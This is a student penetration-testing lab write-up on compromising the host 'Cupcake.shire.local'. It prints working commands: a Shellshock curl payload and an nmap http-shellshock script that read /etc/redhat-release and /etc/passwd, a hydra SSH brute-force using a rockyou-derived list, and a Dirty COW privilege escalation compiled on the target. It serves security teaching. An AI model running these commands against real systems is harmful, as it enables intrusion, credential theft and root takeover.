# Cupcake.shire.local
## Steps:
### 1. Active Recon
***
Version detection: ```sudo nmap -sV 10.0.5.23 -O``` shows that http is open using Apache httpd 2.2.15 and ssh is open using OpenSSH 5.3. Thanks to this, we also know that the OS is likely CentOS.

This latter part was confirmed with ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/redhat-release' bash -s :'' http://10.0.5.23/cgi-bin/status```

The command executes bash script against the vulnerable http service (will be explained in Step 3). It uses cat (/bin/cat) to read the OS version (/etc/redhat-release).

### 2. Other Scans
***
```nmaptocsv``` exports an nmap scan to a .csv file which can be opened in a spreadsheet, like excel. Requires ```python3-pip```

### 3. Vulnerability Detection
***
Searching Google and using [searchsploit](https://github.com/jfustolojr/SEC-335/wiki/Metasploit-and-Searchsploit) provided exploits against the Apache version running on httpd. It allows remote scripts to be executed and the website's directory allows for full traversal of the system.

### 4. Remote Code Execution
***
Taking inspiration from the code from step 1, and using nmap's http script executer, we can read the contents of ```/etc/passwd``` to discover users:

```sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/cat /etc/passwd" 10.0.5.23```

The base command: ```sudo nmap -sV -p 80 10.0.5.23``` runs a version scan against port 80, our http port.

Specifying a script to run during this scan, http-shellshock, allows us to run bash scripts against the target.

As for the arguments passed, ```uri=/cgi-bin/status``` specifies the weak security page and ```cmd="echo ; echo ; /bin/cat /etc/passwd"``` is the script that will run, using cat to read the contents of /etc/passwd. The result is a list of users, their homepages, and if they can be logged into. 

We found that samwise can be logged into and decided to target them.
### 5. Login
***
After discovering samwise's account, we did a basic search of the rockyou password file for samwise:

```zcat /usr/share/wordlists/rockyou.txt.gz | grep samwise```

This provided a list of 22 passwords all containing "samwise." We then used a tool called [hydra](https://github.com/jfustolojr/SEC-335/wiki/Hydra) to run through the list of passwords via ssh connections and discover his password. We were then able to log into samwise's account via ssh.
### 6. Privilege escalation
***
Once we had access to the system, we used [searchsploit](https://github.com/jfustolojr/SEC-335/wiki/Metasploit-and-Searchsploit) again to find an exploit to escalate to an administrator account. Searching for exploits that involved our Linux Kernel Version (2.6), we found some 'Dirty COW' exploits. Now we just needed to transfer the script called 40839.c to the target system (in kali it was stored under ```/usr/share/exploitdb/exploits```).

I accomplished this by invoking a python SimpleHTTP server and connecting to it with wget while logged in as samwise. From there, we used a compiler to be able to execute the script. I don't understand how the command completely works, but it is:

```gcc 40839.c -o [FILENAME] -lpthread -lcrypt```

Then, we ran the compiled exploit, provided a password for the new root user, and were able to log in and achieve root permissions.